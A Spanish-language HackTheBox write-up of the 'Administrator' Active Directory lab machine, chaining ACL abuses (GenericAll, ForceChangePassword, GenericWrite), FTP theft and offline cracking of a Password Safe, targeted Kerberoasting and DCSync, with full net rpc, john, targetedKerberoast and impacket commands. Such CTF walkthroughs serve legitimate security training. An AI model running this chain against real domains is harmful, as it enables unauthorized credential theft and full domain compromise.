---
maquina: Administrator
plataforma: HackTheBox
so: Windows
dificultad: Media
area: Active Directory
fecha: 2026-12-29
tags: [Active Directory, ACL, Kerberoasting, DCSync, Password Cracking]
cadena: [Brecha asumida, GenericAll, ForceChangePassword, FTP / Password Safe (.psafe3), Kerberoasting dirigido (WriteSPN), DCSync]
resumen: "Writeup de Administrator (HackTheBox): DC de Active Directory. Cadena de abuso de ACL (GenericAll, ForceChangePassword, GenericWrite), un Password Safe robado por FTP, Kerberoasting dirigido y DCSync hasta Domain Admin."
---

Administrator es una máquina Windows de dificultad media, consiste en un **controlador de dominio (DC)** que se recorre casi por completo **encadenando abusos de ACL** sobre Active Directory (**GenericAll**,**GenericWrite** y **ForceChangePassword**).

Se obtiene un usuario perteneciente al grupo **Share Moderators**, el cual se infiere que puede acceder al servicio **FTP** donde se logra robar un **Password Safe**

Sobre dicho **Password Safe** se obtiene el hash para su posterior crackeo offline, y una vez obtenida su contraseña se accede a él, obteniendo varias credenciales. Una de ellas es válida y tiene permisos GenericWrite sobre un usuario, por lo que se procede con **Kerberoasting dirigido**, obteniendo acceso al nuevo usuario que presenta permisos para realizar **DCSync** sobre el dominio.

---

## 1. Reconocimiento y enumeración inicial

En **Administrator** se parte desde un escenario de brecha asumida con las credenciales para el usuario **Olivia**. Por lo tanto, lo primero que se realiza es un escaneo de puertos sobre el host para ver la superficie de ataque existente.

```bash
nmap -Pn -n -p- --min-rate 5000 10.129.5.198
```
![Resultado de escaneo de puertos con nmap](./images/administrator1.png)

Los puertos abiertos son el 21, 53, 88, 135, 139, 389, 445, 464, 593, 636, 3268, 3269, 5985 y 9389. Una vez obtenidos los puertos abiertos, se procede a realizar un escaneo detallado de cada uno de los puertos abiertos descubiertos, con el objetivo de obtener más información y ampliar la información acerca del objetivo.

```bash
nmap -Pn -n -p21,53,88,135,139,389,445,464,593,636,3268,3269,5985,9389 --min-rate 5000 -sSCV 10.129.5.198
```

![Resultado de escaneo detallado de servicios con nmap](./images/administrator2.png)

De los resultados obtenidos se pueden obtener las siguientes conclusiones:

- El objetivo es un DC perteneciente al dominio *administrator.htb*. Se puede inferir a partir de los puertos abiertos, en este caso 88 perteneciente a Kerberos, el 53 perteneciente a DNS y también común en DCs. El puerto 389/636 pertenecientes a LDAP, y 445 para SMB. Todos estos puertos son comunes en DC.

Se confirman las credenciales otorgadas utilizando el comando:

```bash
nxc smb 10.129.5.198 -u olivia -p '<contraseña>'
```

![Ejecución del comando nxc](./images/administrator3.png)

Se confirma nuestra hipótesis, y efectivamente estamos ante un DC perteneciente al dominio *administrator.htb*.

Se intenta en primer lugar, acceder al servicio **FTP**, tanto como usuario anónimo como con el usuario **Olivia**, sin éxito en ambos casos.

Por lo tanto, se procede con la ingesta en **BloodHound** para la enumeración del **Active Directory**.


## 2. Acceso inicial (cadena de ACL → FTP → Password Safe)

Una vez ingestado **BloodHound**, se busca el usuario **Olivia** para ver si presenta algún permiso deficiente o mal configurado sobre otro usuario/grupo/objeto e ir pivotando lateralmente.

### 2.1 Abuso de ACL encadenado (Olivia → michael → benjamin)

Se encuentra que a partir de **Olivia** se pueden ir encadenando permisos mal configurados o deficientes para ir pivotando entre usuarios.

- **GenericAll** sobre **Michael**: Al tener dicho permiso permite el cambio de contraseña del usuario **Michael**.

![Enumeración de permiso GenericAll sobre michael en BloodHound](./images/administrator4.png)

De esta forma, utilizando el servicio RPC, se puede cambiar la contraseña:

```bash
net rpc password michael 'newpassword1234!' -U administrator.htb/olivia -S 10.129.5.198
```

![Cambio de contraseña utilizando el servicio RPC](./images/administrator5.png)

Se confirma dicho cambio:

```bash
nxc smb 10.129.5.198 -u michael -p 'newpassword1234!'
```

![Autenticación exitosa con las nuevas credenciales](./images/administrator8.png)

- **ForceChangePassword** sobre **Benjamin**: El usuario **Michael** obtenido anteriormente tiene el permiso **ForceChangePassword** que permite cambiar la contraseña.

![Enumeración de permiso ForceChangePassword sobre benjamin en BloodHound](./images/administrator7.png)

Por lo tanto, utilizando el anterior comando, se puede cambiar la contraseña de nuevo:

```bash
net rpc password benjamin 'newpassword1234!' -U administrator.htb/michael -S 10.129.5.198
```

![Cambio de contraseña utilizando el servicio RPC](./images/administrator9.png)

Se confirma dicho cambio:

```bash
nxc smb 10.129.5.198 -u benjamin -p 'newpassword1234!'
```
![Autenticación exitosa con las nuevas credenciales](./images/administrator6.png)

### 2.2 FTP y el backup.psafe3

El usuario **Benjamin** pertenece al grupo **Share Moderators**, lo que hace sospechar que puede ser utilizado para moderar carpetas compartidas. Por lo tanto, se busca tanto en posibles shares smb y FTP, para ver si puede acceder a recursos.

En Shares SMB no se tiene suerte, y no lista ningún recurso interesante. 

```bash
nxc smb 10.129.5.198 -u benjamin -p 'newpassword1234!' --shares
```

![Enumeración no exitosa de shares SMB](./images/administrator10.png)

En el servicio FTP se ha probado hasta ahora intentar autenticarse con cada uno de los usuarios que se han ido descubriendo, sin éxito con ninguno. Sin embargo, con el usuario **Benjamin** se logra acceso exitoso al servicio FTP, y tras listar su contenido se descubre un gestor de contraseñas llamado **Backup.psafe3**. 

```bash
ftp ftp://benjamin:'newpassword1234!'@10.129.5.198
```

![Acceso exitoso y exfiltración del archivo .psafe3](./images/administrator11.png)

Se procede con su exfiltración al equipo atacante y, tras tratar de abrirlo con `pwsafe`, se observa que necesita una contraseña para leer su contenido. Por lo tanto se procede a obtener el hash de la contraseña utilizando la herramienta *pwsafe2john*, y se realiza su posterior crackeo offline con éxito.

```bash
pwsafe2john Backup.psafe3 > backup.hash
```

![Obtención del hash utilizando la herramienta pwsafe2john](./images/administrator12.png)

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt backup.hash
```
![Crackeo del hash utilizando JohnTheRipper](./images/administrator13.png)

Al acceder al gestor de contraseñas, se encuentra un backup con tres credenciales de los usuarios: **alexander**, **emily** y **emma**.

![Contenido del gestor de contraseñas](./images/administrator14.png)

Se prueban todas las credenciales para ver la validez de cada una de ellas, y tras ello se concluye con la validez de la cuenta **emily** únicamente.

![Autenticación no exitosa del usuario alexander](./images/administrator15.png)

![Autenticación exitosa del usuario emily](./images/administrator16.png)

![Autenticación no exitosa del usuario emma](./images/administrator17.png)

## 3. Escalada de privilegios

### 3.1 Kerberoasting dirigido (emily → ethan)

Se enumera el usuario **Emily** en BloodHound y se descubre un permiso **GenericWrite** sobre el usuario **Ethan**. Esto permite editar el atributo *SPN* y realizar un ataque de **Kerberoasting dirigido** para obtener su hash.

```bash
python3 targetedKerberoast.py --request-user ethan -o ethan.hash --dc-host dc.administrator.htb -k --no-pass -d administrator.htb -u emily
```

![Kerberoasting dirigido sobre ethan](./images/administrator18.png)

Una vez obtenido su hash se procede al crackeo del mismo utilizando JohnTheRipper.

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt ethan.hash
```

![Crackeo del hash exitoso](./images/administrator19.png)

Se procede a la enumeración de los permisos del usuario **Ethan** en BloodHound.

### 3.2 DCSync (ethan → dominio)

Durante la enumeración de los permisos de **Ethan** en BloodHound se observa que tiene permiso **DCSync** sobre el dominio **administrator.htb**. Por lo tanto se procede a realizar un ataque de replicación de dominio para *dumpear* el **NTDS.dit**, y por lo tanto se compromete con éxito el dominio completo.

```bash
impacket-secretsdump administrator.htb/ethan:'<contraseña>'@10.129.5.198
```

![Dumpeo exitoso del NTDS.dit a través de ataque de replicación de dominio](./images/administrator20.png)

Se confirma el acceso por evil-winrm con el hash del Administrador del dominio, obteniendo un ticket TGT para el mismo.

```bash
impacket-getTGT -hashes aad3b435b51404eeaad3b435b51404ee:<hash> -dc-ip 10.129.5.198 administrator
```

![Se obtiene un ticket TGT para Administrator](./images/administrator21.png)

Se accede por winrm y se obtienen las flags:

![Se accede por winrm utilizando el ticket TGT obtenido con anterioridad](./images/administrator22.png)

![Se obtienen las flags con éxito](./images/administrator23.png)

## Lo que aprendí

Administrator es un recorrido casi puro por **abusos de ACL** encadenados, con la gracia de que el eslabón que lo desbloquea todo está en un servicio (FTP) que al principio parecía muerto. Lo que me llevo:

- **La cadena de ACL se sigue, no se adivina**: BloodHound marca `GenericAll` → `ForceChangePassword` → `GenericWrite`, y cada ACE lleva al siguiente. Un usuario cualquiera pivota hasta el dominio solo encadenando permisos mal puestos.
- **No descartes un servicio "muerto"**: el FTP no dejaba entrar a nadie hasta que **benjamin**, por pertenecer a **Share Moderators**, sí tuvo acceso. La pista era el grupo raro; conviene revisitar los servicios aparcados cada vez que ganas una identidad nueva.
- **Un Password Safe es loot**: `pwsafe2john` + John sacan la clave maestra del `.psafe3`, y dentro había credenciales reutilizables.
- **GenericWrite = Kerberoasting dirigido**: con escritura sobre el SPN de **ethan** se le fuerza un SPN, se pide el TGS y se crackea offline, sin tocar su contraseña. ↳ a fondo en [Targeted Kerberoasting (WriteSPN)](/blog/targeted-kerberoasting-writespn/).
- **DCSync cierra la máquina**: ethan tenía derechos de replicación → se vuelca el `ntds.dit` y, con el hash del Administrator, Overpass-the-Hash hasta el dominio.

Candidata a post de concepto propio: la **cadena de abuso de ACL** (GenericAll / ForceChangePassword / GenericWrite), que aún no tiene post en el blog.
